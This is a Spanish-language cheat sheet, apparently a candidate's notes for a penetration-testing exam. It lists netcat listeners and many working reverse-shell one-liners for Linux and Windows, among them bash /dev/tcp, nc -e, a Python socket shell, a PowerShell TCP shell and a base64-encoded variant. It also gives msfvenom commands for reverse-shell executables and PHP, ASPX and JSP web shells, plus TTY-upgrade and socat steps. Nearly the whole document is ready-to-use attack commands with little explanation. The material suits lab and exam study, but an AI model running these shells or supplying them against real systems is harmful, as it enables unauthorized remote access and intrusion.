# Comandos — Shells y TTY

> `multi/handler` y `msfvenom` están permitidos contra todas las máquinas; el **payload Meterpreter**, solo en la máquina donde "gastes" Metasploit. Para todo lo demás, usa shells de netcat/socat.

## Listener

```bash
nc -lvnp 443
rlwrap nc -lvnp 443          # rlwrap = historial y flechas (mejor)
# Múltiples sesiones a la vez
# tmux: Ctrl+b " (split) para tener varios listeners
```

## Reverse shells (en la víctima)

### Linux

```bash
bash -i >& /dev/tcp/$LHOST/443 0>&1
bash -c 'bash -i >& /dev/tcp/'$LHOST'/443 0>&1'
sh -i >& /dev/tcp/$LHOST/443 0>&1
nc $LHOST 443 -e /bin/bash
nc $LHOST 443 -c /bin/bash
mkfifo /tmp/f; nc $LHOST 443 < /tmp/f | /bin/sh > /tmp/f 2>&1; rm /tmp/f
python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect(("'$LHOST'",443));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn("/bin/bash")'
# base64 si hay caracteres problemáticos
echo -n 'bash -i >& /dev/tcp/LHOST/443 0>&1' | base64
# víctima: echo <b64> | base64 -d | bash
```
Referencia: <https://www.revshells.com> (genera y copia; no requiere IA).

### Windows

```powershell
# PowerShell (una línea)
powershell -nop -c "$c=New-Object Net.Sockets.TCPClient('$LHOST',443);$s=$c.GetStream();[byte[]]$b=0..65535|%{0};while(($i=$s.Read($b,0,$b.Length)) -ne 0){$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$sb=(iex $d 2>&1|Out-String);$sb2=$sb+'PS '+(pwd).Path+'> ';$sr=([text.encoding]::ASCII).GetBytes($sb2);$s.Write($sr,0,$sr.Length);$s.Flush()}"
# nc.exe
nc.exe $LHOST 443 -e cmd.exe
# ConPtyShell (shell interactiva real en Windows)
```

## msfvenom (payloads)

```bash
# Windows exe (shell simple, permitido con multi/handler)
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f exe -o rev.exe
# Linux elf
msfvenom -p linux/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f elf -o rev.elf
# Web
msfvenom -p php/reverse_php LHOST=$LHOST LPORT=443 -f raw -o rev.php
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f aspx -o rev.aspx
msfvenom -p java/jsp_shell_reverse_tcp LHOST=$LHOST LPORT=443 -f raw -o rev.jsp
msfvenom -p windows/x64/shell_reverse_tcp LHOST=$LHOST LPORT=443 -f msi -o rev.msi
# Handler (permitido en todas)
# msfconsole -q -x "use multi/handler; set payload windows/x64/shell_reverse_tcp; set LHOST $LHOST; set LPORT 443; run"
```

---

## Upgrade a TTY completa (Linux)

```bash
# 1) spawn pty
python3 -c 'import pty; pty.spawn("/bin/bash")'
# o: script -qc /bin/bash /dev/null
# 2) background
Ctrl+Z
# 3) en Kali
stty raw -echo; fg
# 4) ENTER, luego en la shell:
export TERM=xterm
export SHELL=/bin/bash
stty rows 50 columns 200      # usa 'stty -a' en Kali para tus valores
```

Alternativas si no hay python:
```bash
/usr/bin/script -qc /bin/bash /dev/null
# socat (full TTY) — en Kali y víctima:
# Kali:    socat file:`tty`,raw,echo=0 TCP-LISTEN:443
# Víctima: socat TCP:$LHOST:443 EXEC:'bash -li',pty,stderr,setsid,sigint,sane
```

## Estabilizar en Windows
- Usa **ConPtyShell** o una sesión de `evil-winrm` para tener una shell manejable.
- Para subir archivos y herramientas, ver [07-Transferencia-archivos.md](07-Transferencia-archivos.md).
